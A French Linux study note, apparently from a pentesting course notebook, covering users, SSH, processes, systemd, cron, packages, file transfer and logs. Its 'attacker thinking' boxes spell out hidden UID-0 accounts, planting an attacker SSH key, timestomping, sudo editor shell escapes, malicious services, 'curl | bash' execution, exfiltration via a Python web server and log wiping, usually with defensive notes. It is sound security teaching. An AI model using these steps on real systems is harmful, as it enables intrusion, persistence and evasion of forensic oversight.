---
titre: "Linux — Utilisateurs, processus et administration"
theme: "Systèmes / Linux"
niveau: "Fondamental → Intermédiaire"
langue: fr
salles_liees:
  - "Linux Fundamentals Part 2"
  - "Linux Fundamentals Part 3"
tags: [linux, utilisateurs, processus, systemd, cron, paquets, ssh, logs, transfert]
maj: 2026-09-20
---

# Linux — Utilisateurs, processus et administration

> **En une phrase.** Après avoir su *lire* une machine (chapitre 01), il faut savoir la
> *faire tourner* : qui a le droit d'y faire quoi, ce qui s'y exécute, ce qui redémarre
> tout seul. C'est exactement la carte que dresse un attaquant pour s'installer, et celle
> qu'un défenseur surveille pour le débusquer.

**Analogie directrice.** Une machine Linux est un immeuble de bureaux la nuit. Les
**utilisateurs** sont les badges d'accès ; les **processus** sont les employés encore au
travail ; les **services** sont les systèmes qui tournent sans personne (chauffage,
alarme) ; les **tâches planifiées** sont les rondes programmées du gardien. Pour prendre
le contrôle, on s'intéresse à un badge oublié, un employé qu'on peut manipuler, ou une
ronde qu'on détourne à son profit.

---

## 1. Utilisateurs et groupes

### 1.1 Le modèle

Sous Linux, **tout est un compte**. Chaque compte a un identifiant numérique unique,
l'**UID** (*User ID*). Le compte le plus puissant est **root**, dont l'UID est
**toujours `0`** — c'est ce chiffre, pas le nom, qui confère les pleins pouvoirs.

| Type de compte | UID | Rôle |
|---|---|---|
| **root** | 0 | Superutilisateur, pouvoir total |
| Comptes système | 1–999 | Services (www-data, mysql, sshd…) — pas d'humain derrière |
| Comptes humains | ≥ 1000 | Les vrais utilisateurs |

> **Le détail qui tue.** root n'est pas défini par son *nom* mais par son *UID = 0*. Si
> tu peux créer un second compte avec UID 0, tu as un second root, discret. C'est une
> technique de persistance classique : `useradd -o -u 0 -g 0 support` crée un « support »
> qui est root sans en avoir l'air.

### 1.2 Les fichiers qui gouvernent tout

Trois fichiers, à connaître par cœur — ce sont des cibles de reconnaissance prioritaires :

```bash
cat /etc/passwd      # liste de TOUS les comptes (lisible par tous)
cat /etc/shadow      # mots de passe HACHÉS (lisible par root seulement)
cat /etc/group       # les groupes et leurs membres
```

Anatomie d'une ligne de `/etc/passwd` :

```
ablo:x:1000:1000:Ablo,,,:/home/ablo:/bin/bash
 │   │  │    │     │         │           │
 │   │  │    │     │         │           └── shell de connexion
 │   │  │    │     │         └────────────── répertoire personnel
 │   │  │    │     └──────────────────────── commentaire (nom réel, GECOS)
 │   │  │    └────────────────────────────── GID (groupe principal)
 │   │  └─────────────────────────────────── UID
 │   └────────────────────────────────────── mot de passe (x = dans /etc/shadow)
 └────────────────────────────────────────── nom d'utilisateur
```

> **Pertinence sécurité — /etc/passwd est une mine.** Il est **lisible par tout le
> monde**. Il te donne : la liste des cibles (noms de comptes), qui a un vrai shell (donc
> se connecte vraiment — cherche `/bin/bash`, méfie-toi de `/usr/sbin/nologin`), et
> l'emplacement des dossiers personnels à fouiller. Un `/etc/passwd` **inscriptible**
> (erreur de config rarissime mais dévastatrice) = ajouter son propre root.

Le champ shell révèle beaucoup : un compte de service avec `/bin/bash` au lieu de
`/usr/sbin/nologin` est une anomalie — quelqu'un l'a peut-être transformé en porte
dérobée.

### 1.3 Changer d'identité

```bash
su                   # devenir root (demande le mot de passe de root)
su -                 # idem, avec l'environnement complet de root (recommandé)
su ablo              # devenir l'utilisateur ablo
sudo -i              # obtenir un shell root via sudo (avec SON mot de passe à soi)
sudo -u www-data bash # lancer un shell en tant que www-data
```

> **`su` contre `sudo` : différence capitale.** `su` demande le mot de passe du compte
> **cible** (il faut connaître celui de root). `sudo` demande **ton propre** mot de passe
> et vérifie que tu figures dans `/etc/sudoers`. En entreprise, root n'a souvent aucun mot
> de passe utilisable et tout passe par `sudo` — c'est traçable et révocable.

### 1.4 Gérer les comptes (administration)

```bash
sudo useradd -m -s /bin/bash julie   # créer julie (-m = dossier perso, -s = shell)
sudo passwd julie                    # définir/changer son mot de passe
sudo usermod -aG sudo julie          # AJOUTER julie au groupe sudo (-a essentiel !)
sudo userdel -r julie                # supprimer julie et son dossier (-r)
groups julie                         # groupes de julie
id julie                             # UID, GID, groupes
```

> **Piège qui coûte un compte.** `usermod -G sudo julie` **remplace** tous les groupes de
> julie par le seul groupe `sudo`. `usermod -aG sudo julie` (avec `-a`, *append*) l'y
> **ajoute** sans toucher au reste. Oublier le `-a` a viré des utilisateurs de tous leurs
> groupes en production plus d'une fois.

> **Penser comme un agent.** Après un accès, les groupes de l'utilisateur sont une carte
> au trésor : `sudo` (privilèges root), `docker` (évasion triviale vers root — le démon
> Docker tourne en root), `lxd`, `adm` (lecture des logs), `disk` (lecture brute du
> disque, donc de `/etc/shadow`). `id` est le deuxième réflexe après `whoami`.

---

## 2. Se connecter à distance : SSH

**SSH** (*Secure Shell*) est le protocole standard pour ouvrir un shell sur une machine
distante, à travers un canal **chiffré**. C'est par là qu'on administre 99 % des serveurs
Linux — et par là qu'on tente de s'y introduire.

```bash
ssh ablo@10.10.14.7                 # connexion par mot de passe
ssh ablo@10.10.14.7 -p 2222         # port non standard (-p)
ssh -i cle_privee.pem ablo@cible    # connexion par clé (sans mot de passe)
ssh ablo@cible "id; hostname"       # exécuter des commandes sans session interactive
```

**Les clés SSH.** Plutôt qu'un mot de passe, SSH s'appuie surtout sur une paire de clés :
une **privée** (`id_rsa`, jalousement gardée) et une **publique** (`id_rsa.pub`, déposée
sur le serveur dans `~/.ssh/authorized_keys`). Détail complet dans [[13-crypto-cle-publique]].

```bash
ssh-keygen -t ed25519               # générer une paire de clés moderne
cat ~/.ssh/id_ed25519.pub           # ma clé publique (à déposer sur la cible)
chmod 600 ~/.ssh/id_rsa             # une clé privée DOIT être en 600, sinon SSH refuse
```

> **Penser comme un agent — la persistance par clé SSH.** Le geste post-exploitation le
> plus propre : ajouter **sa propre** clé publique au fichier `~/.ssh/authorized_keys` de
> la cible. On revient quand on veut, sans mot de passe, sans rien casser :
>
> ```bash
> echo "ssh-ed25519 AAAA...ma_cle attaquant" >> /home/victime/.ssh/authorized_keys
> ```
>
> Côté défense, ce fichier doit être surveillé comme le lait sur le feu : toute ligne
> inconnue = compromission. C'est un cas d'école du chapitre 01 (« `>>` = persistance »).

> **Piège des permissions SSH.** SSH **refuse** d'utiliser une clé privée dont les
> permissions sont trop ouvertes (`Permissions 0644 for 'id_rsa' are too open`). Une clé
> volée doit être remise en `chmod 600` avant de s'en servir.

---

## 3. Manipuler fichiers et dossiers

Créer, copier, déplacer, supprimer — les gestes de base de toute opération.

```bash
touch fichier.txt              # créer un fichier vide (ou mettre à jour sa date)
mkdir dossier                  # créer un dossier
mkdir -p a/b/c                 # créer toute une arborescence d'un coup (-p)
cp source dest                 # copier un fichier
cp -r dossier1 dossier2        # copier un dossier et son contenu (-r récursif)
mv ancien nouveau              # déplacer OU renommer (c'est la même commande)
rm fichier                     # supprimer un fichier
rm -r dossier                  # supprimer un dossier et son contenu
rm -rf dossier                 # forcer, sans confirmation (DANGEREUX)
ln -s /chemin/cible raccourci  # créer un lien symbolique (raccourci)
```

| Commande | Rôle | Piège |
|---|---|---|
| `touch` | Créer un fichier vide | Sert aussi à **maquiller une date** de modification (anti-forensique) |
| `mv` | Déplacer **et** renommer | Écrase la cible sans prévenir si elle existe |
| `rm -rf` | Suppression forcée | **Aucune corbeille.** `rm -rf ./ *` a effacé des serveurs entiers |
| `ln -s` | Lien symbolique | Peut pointer vers un fichier sensible — vecteur d'attaque (voir privesc) |

> **Désobéir — l'anti-forensique par `touch`.** Un défenseur se fie aux **dates** des
> fichiers pour reconstituer une intrusion (*timeline*). `touch -r fichier_légitime
> mon_implant` copie la date d'un fichier système sur ton implant : il se fond dans la
> masse. C'est du *timestomping*. Le défenseur riposte en comparant plusieurs horodatages
> (les métadonnées `ctime` sont plus dures à falsifier — voir [[23-defense-forensique]]).

---

## 4. Éditer des fichiers : nano et vim

Sur une cible, pas d'éditeur graphique. Deux outils règnent en ligne de commande.

**`nano`** — simple, pour aller vite :

```bash
nano fichier.conf
# Ctrl+O = enregistrer (Write Out), Ctrl+X = quitter, Ctrl+W = chercher
```

**`vim`** — puissant, omniprésent, déroutant au début. Le minimum vital pour ne jamais
rester coincé :

| Touche | Effet |
|---|---|
| `i` | Passer en mode **insertion** (écrire) |
| `Échap` | Revenir en mode **commande** |
| `:w` | Enregistrer |
| `:q` | Quitter |
| `:wq` ou `ZZ` | Enregistrer **et** quitter |
| `:q!` | Quitter **sans** enregistrer (forcer) |
| `/motif` | Chercher |
| `dd` | Supprimer la ligne courante |

> **Le piège universel.** « Comment je sors de vim ?! » — la panique du débutant. Réponse :
> `Échap` puis `:q!` puis Entrée. On y est **tous** restés bloqués.

> **Penser comme un agent — GTFOBins.** Beaucoup d'éditeurs (`vim`, `nano`, `less`, même
> `man`) peuvent **lancer un shell** depuis leur interface. Si un de ces programmes est
> exécutable en `sudo` (`sudo vim` autorisé dans sudoers), on ouvre un shell root depuis
> l'éditeur : dans vim, `:!/bin/bash`. C'est le cœur de [[03-linux-escalade-privileges]]
> et du site **GTFOBins**, qui répertorie tous ces détournements.

---

## 5. Les processus : ce qui s'exécute

Un **processus** est un programme en cours d'exécution. Chacun a un **PID** (*Process
ID*) unique et un **propriétaire** (l'utilisateur sous l'identité duquel il tourne).

### 5.1 Observer

```bash
ps aux                    # TOUS les processus, format détaillé (le plus courant)
ps aux | grep nginx       # ne garder que les processus nginx
ps -ef                    # autre format complet (avec les processus parents)
top                       # moniteur temps réel (quitter : q)
htop                      # version moderne et lisible de top (si installé)
pstree                    # arbre des processus (qui a lancé qui)
```

Lecture d'une ligne `ps aux` :

```
www-data  1337  0.4  1.2  55210 24800 ?  S  10:30  0:02  /usr/sbin/apache2
   │       │    │    │                      │   │            │
   │       │    │    └── % mémoire          │   │            └── commande lancée
   │       │    └─────── % CPU              │   └── heure de démarrage
   │       └──────────── PID                └── état (S=dormant, R=actif, Z=zombie)
   └──────────────────── propriétaire (SOUS quelle identité il tourne)
```

> **Penser comme un agent.** `ps aux` est de l'or en reconnaissance :
> - **Sous quelle identité** tourne un service ? Un processus root mal codé = cible
>   d'escalade.
> - **Des mots de passe en argument.** Certains programmes lancés avec `--password=xxx`
>   exposent le secret **à quiconque fait `ps aux`**. On en trouve régulièrement.
> - **Des processus internes** (bases de données, agents) qui n'écoutent que localement —
>   des services à attaquer une fois sur la machine.

### 5.2 Contrôler et signaux

```bash
kill 1337                 # demander poliment au PID 1337 de s'arrêter (signal TERM)
kill -9 1337              # le TUER de force (signal KILL, irrécupérable)
killall apache2          # tuer tous les processus de ce nom
pkill -f "python -m http" # tuer par motif de ligne de commande
```

Un **signal** est un message envoyé à un processus. Les trois à connaître :

| Signal | Numéro | Effet |
|---|---|---|
| `SIGTERM` | 15 | « Termine-toi proprement » (par défaut) — le processus peut nettoyer |
| `SIGKILL` | 9 | « Meurs immédiatement » — non ignorable, aucun nettoyage |
| `SIGHUP` | 1 | « Recharge ta configuration » (souvent utilisé pour les services) |

### 5.3 Tâches de fond et persistance de session

```bash
commande &                # lancer en arrière-plan
jobs                      # lister les tâches de fond de ce shell
fg %1                     # ramener la tâche 1 au premier plan
bg %1                     # relancer la tâche 1 en arrière-plan
Ctrl+Z                    # suspendre la tâche du premier plan
nohup commande &          # continuer même après déconnexion (survit à la fermeture)
```

> **Penser comme un agent.** `nohup ./implant &` ou un `&` bien placé permet à une charge
> de **survivre à la fermeture de la session** SSH. Combiné à `disown`, le processus se
> détache complètement du terminal. C'est la persistance la plus rudimentaire — et la
> première que cherche un analyste dans `ps aux`.

---

## 6. Services et systemd

Un **service** (ou *daemon*) est un programme qui tourne en permanence en arrière-plan,
sans terminal : serveur web, base de données, SSH… Sur les Linux modernes, ils sont gérés
par **systemd** via la commande `systemctl`.

```bash
systemctl status ssh        # état d'un service (actif ? depuis quand ? erreurs ?)
systemctl start nginx       # démarrer
systemctl stop nginx        # arrêter
systemctl restart nginx     # redémarrer
systemctl enable nginx      # démarrage AUTOMATIQUE au boot (persistance !)
systemctl disable nginx     # ne plus démarrer au boot
systemctl list-units --type=service   # tous les services
systemctl list-units --type=service --state=running  # ceux qui tournent
```

> **Persistance vs exécution — la nuance qui compte.** `start` lance le service **une
> fois, maintenant**. `enable` le fait démarrer **à chaque redémarrage**. Un attaquant qui
> veut survivre à un reboot fait un `enable`. Un défenseur qui traque une compromission
> compare la liste des services `enabled` à une référence saine.

> **Penser comme un agent — le service malveillant.** Créer son propre service systemd
> (un fichier `.service` dans `/etc/systemd/system/`) qui lance une charge et est
> `enabled` = persistance robuste, relancée à chaque boot, qui ressemble à un service
> légitime. C'est pour ça que tout fichier `.service` récent ou inhabituel est suspect.

---

## 7. Tâches planifiées : cron

**cron** exécute des commandes **à intervalles réguliers**, automatiquement. C'est l'outil
d'automatisation historique de Linux — et un nid à escalade de privilèges.

```bash
crontab -l                  # lister MES tâches planifiées
crontab -e                  # éditer mes tâches
sudo crontab -l -u root     # voir les tâches de root (si on a le droit)
cat /etc/crontab            # tâches système (avec le champ "utilisateur")
ls -la /etc/cron.*          # cron.daily, cron.hourly… scripts lancés périodiquement
```

Format d'une ligne cron (cinq champs de temps + la commande) :

```
*  *  *  *  *  commande
│  │  │  │  │
│  │  │  │  └── jour de la semaine (0-7, 0 et 7 = dimanche)
│  │  │  └───── mois (1-12)
│  │  └──────── jour du mois (1-31)
│  └─────────── heure (0-23)
└────────────── minute (0-59)

# Exemples
0 2 * * *   /usr/bin/backup.sh        # tous les jours à 02:00
*/5 * * * * /usr/bin/check.sh          # toutes les 5 minutes
```

> **Penser comme un agent — l'escalade par cron.** Le scénario classique : root a planifié
> un script (`/opt/backup.sh`) qui s'exécute **en tant que root** toutes les minutes. Si
> ce script est **inscriptible** par ton utilisateur, tu y ajoutes une ligne qui te donne
> un shell root, et tu attends 60 secondes. Chasse systématique :
>
> ```bash
> cat /etc/crontab
> ls -la /etc/cron.d/ /etc/cron.daily/
> find / -writable -name "*.sh" 2>/dev/null   # scripts inscriptibles
> ```
>
> Développé dans [[03-linux-escalade-privileges]].

---

## 8. Gestion des paquets (Debian/Ubuntu)

Installer, mettre à jour, supprimer des logiciels. Sur Debian/Ubuntu, c'est **APT**.

```bash
sudo apt update             # rafraîchir la liste des paquets disponibles
sudo apt upgrade            # mettre à niveau les paquets installés
sudo apt install nmap       # installer un paquet
sudo apt remove nmap        # désinstaller
sudo apt search wireshark   # chercher un paquet
apt list --installed        # tout ce qui est installé
dpkg -l                     # idem, niveau plus bas
dpkg -i paquet.deb          # installer un .deb téléchargé manuellement
```

> **`update` ≠ `upgrade`.** `apt update` ne met **rien** à jour : il rafraîchit seulement
> le *catalogue*. C'est `apt upgrade` qui installe réellement les nouvelles versions.
> L'enchaînement correct : `apt update && apt upgrade` (le `&&` du chapitre 01 — on ne met
> à niveau que si le catalogue s'est bien rafraîchi).

> **Pertinence sécurité.** La liste des paquets et leurs **versions** est une carte des
> vulnérabilités. Un `dpkg -l | grep sudo` qui révèle une vieille version de sudo peut
> pointer vers une CVE d'escalade connue. Côté défense : maintenir à jour, c'est fermer
> ces portes.

---

## 9. Transférer des fichiers

Faire entrer un outil sur une cible, ou en sortir des données : compétence centrale.

```bash
wget http://serveur/outil.sh            # télécharger un fichier
wget http://serveur/outil.sh -O /tmp/o  # en choisissant le nom de sortie
curl http://serveur/outil.sh -o outil   # équivalent avec curl
curl http://serveur/data | bash         # exécuter directement (sans écrire sur disque)
scp fichier ablo@cible:/tmp/            # copier vers une machine distante via SSH
scp ablo@cible:/etc/passwd .            # rapatrier un fichier depuis la cible
```

**Le serveur web instantané** — l'astuce reine pour transférer entre deux machines :

```bash
# Sur la machine SOURCE (ex. Kali), dans le dossier à partager :
python3 -m http.server 8000
# Sur la CIBLE, on récupère :
wget http://IP_KALI:8000/linpeas.sh
```

> **Penser comme un agent.** `python3 -m http.server` transforme n'importe quel dossier en
> serveur web en une seconde : c'est ainsi qu'on livre ses outils (LinPEAS, exploits) sur
> une cible, et qu'on **exfiltre** des données dans l'autre sens. `curl ... | bash`
> exécute une charge **sans jamais l'écrire sur le disque** — moins de traces pour
> l'antivirus. Côté défense, un `http.server` Python qui apparaît dans `ps aux` sur un
> serveur de production est un signal d'alarme majeur.

---

## 10. Les journaux (logs)

Sous Linux, presque tout événement est journalisé. Les logs sont l'arme du défenseur — et
la première chose que l'attaquant cherche à **effacer**.

```bash
ls -la /var/log/                     # le répertoire des journaux
cat /var/log/auth.log                # authentifications (connexions, sudo, ssh)
tail -f /var/log/syslog              # journal système, en temps réel
journalctl                           # journaux systemd (les Linux modernes)
journalctl -u ssh                    # journaux du service ssh uniquement
journalctl -f                        # suivi en temps réel
last                                 # dernières connexions réussies
who                                  # qui est connecté MAINTENANT
```

| Fichier | Contenu |
|---|---|
| `/var/log/auth.log` | Connexions, `sudo`, SSH — **la cible n°1 en forensique** |
| `/var/log/syslog` | Journal système général |
| `/var/log/apache2/` | Journaux du serveur web (traces d'attaques web) |
| `~/.bash_history` | Historique des commandes tapées par l'utilisateur |

> **Désobéir — effacer ses traces (et pourquoi ça se voit).** L'attaquant est tenté de
> vider `/var/log/auth.log` (`echo > /var/log/auth.log`) et son historique
> (`history -c ; rm ~/.bash_history`). Mais **le vide est bruyant** : un fichier de log
> soudain vide, ou un historique effacé, hurle « quelqu'un est passé ». Les défenseurs
> matures **exportent les logs en temps réel** vers un serveur central (un SIEM, voir
> [[25-logs-et-siem]]) — effacer la copie locale ne sert alors à rien, l'original est déjà
> ailleurs. La leçon : la discrétion n'est pas l'effacement, c'est de ne pas déclencher de
> log en premier lieu.

---

## 11. L'arborescence standard (FHS)

Linux range ses fichiers selon une norme, le *Filesystem Hierarchy Standard*. Savoir où
regarder, c'est gagner un temps fou.

| Répertoire | Contenu | Intérêt pour l'agent |
|---|---|---|
| `/etc` | **Configuration** de tout le système | Mots de passe, clés, config des services |
| `/home` | Dossiers personnels des utilisateurs | Fichiers, clés SSH, historiques, secrets |
| `/root` | Dossier personnel de root | Le jackpot (si on peut y entrer) |
| `/var` | Données variables : **logs**, mails, sites web | Forensique, traces, `/var/www` |
| `/tmp` | Fichiers temporaires, **inscriptible par tous** | Zone de travail de l'attaquant (effacé au reboot) |
| `/opt` | Logiciels tiers installés à la main | Scripts maison, souvent mal sécurisés |
| `/usr` | Programmes et binaires du système | Les commandes elles-mêmes |
| `/proc` | Pseudo-système : état **en direct** du noyau | `/proc/<PID>` : détails d'un processus |

> **Penser comme un agent.** `/tmp` est le camp de base : inscriptible par n'importe qui,
> on y dépose ses outils. `/etc` est la salle des coffres : configs et secrets. `/var/www`
> est là où vivent les sites web (donc les identifiants de base de données dans les
> fichiers de config). `/root` est le trophée. Une reconnaissance méthodique passe ces
> répertoires en revue dans cet ordre de valeur.

---

## 12. Penser comme un agent — la synthèse

L'administration et l'attaque sont **le même savoir, deux intentions**. Le tableau de la
prise de contrôle d'une machine Linux :

| Étape | Commande | But de l'agent |
|---|---|---|
| Qui suis-je ? | `whoami; id` | Mesurer mes privilèges |
| Qui d'autre ? | `cat /etc/passwd` | Énumérer les comptes cibles |
| Que puis-je en root ? | `sudo -l` | Trouver le chemin vers root |
| Qu'est-ce qui tourne ? | `ps aux` | Services vulnérables, secrets en argument |
| Qu'est-ce qui redémarre ? | `systemctl list-units`, `crontab -l` | Points de persistance et d'escalade |
| Où sont les secrets ? | `find / -name "*.conf"`, `/var/www`, `~/.ssh` | Moisson d'identifiants |
| Comment je reviens ? | `authorized_keys`, service `.service`, cron | Persistance |
| Comment je disparais ? | logs, `.bash_history` | Anti-forensique (avec prudence) |

---

## 13. Désobéir

- **On te dit « compte de service, pas d'humain ».** Un compte système (`www-data`,
  `mysql`) n'est « pas fait pour se connecter ». Mais s'il a un shell et que tu contrôles
  le service, tu **es** ce compte. La frontière humain/machine est une convention, pas une
  barrière.
- **On te dit « ce processus n'écoute qu'en local ».** Un service lié à `127.0.0.1`
  semble inaccessible de l'extérieur. Une fois **sur** la machine, il est à portée : c'est
  précisément pour ces services internes, souvent moins durcis, qu'on fait du *port
  forwarding* (voir [[10-shells-et-reverse-shells]]).
- **On te dit « le mot de passe n'est pas stocké en clair ».** Vrai dans `/etc/shadow`
  (haché). Mais il traîne peut-être en clair dans un `.bash_history`, un fichier de config,
  une variable d'environnement, ou en argument dans `ps aux`. Le secret bien rangé à un
  endroit fuit souvent à un autre.
- **On te dit « root a un mot de passe très solide ».** On ne le casse pas — on le
  contourne. Un cron root inscriptible, un SUID mal réglé, un `sudo` trop permissif : on
  devient root **sans jamais connaître son mot de passe**. La force du mot de passe protège
  la mauvaise porte.

> **Principe.** Le durcissement d'un système repose sur une chaîne d'hypothèses : « ce
> compte ne sert pas », « ce service reste local », « ce script n'est modifiable que par
> root ». L'agent teste **chaque maillon**. La sécurité réelle d'une machine, c'est celle
> de son maillon le plus faible — jamais celle qu'affiche la doc.

---

## À retenir

1. **root = UID 0**, pas un nom. Un second UID 0 est un second root.
2. **`/etc/passwd`** (lisible par tous) = liste des cibles ; **`/etc/shadow`** (root) =
   les hachages.
3. **`id` et `groups`** juste après `whoami` : les groupes (`sudo`, `docker`, `disk`)
   dessinent le chemin vers root.
4. **`ps aux`** révèle qui exécute quoi — et parfois des mots de passe en argument.
5. **`enable`/`crontab`/`authorized_keys`** = les trois grands lieux de **persistance**.
6. **`python3 -m http.server`** : le couteau suisse du transfert de fichiers.
7. **Les logs** sont l'arme du défenseur ; les effacer localement est bruyant et vain si
   un SIEM les a déjà copiés.

---

## Voir aussi

- [[01-linux-ligne-de-commande]] — la base : navigation, permissions, redirections
- [[03-linux-escalade-privileges]] — transformer un accès utilisateur en root
- [[10-shells-et-reverse-shells]] — obtenir et stabiliser un shell
- [[13-crypto-cle-publique]] — comprendre les clés SSH en profondeur
- [[25-logs-et-siem]] — le versant défensif des journaux
- Fiches salles : [[../salles/linux-fundamentals-part-2]], [[../salles/linux-fundamentals-part-3]]
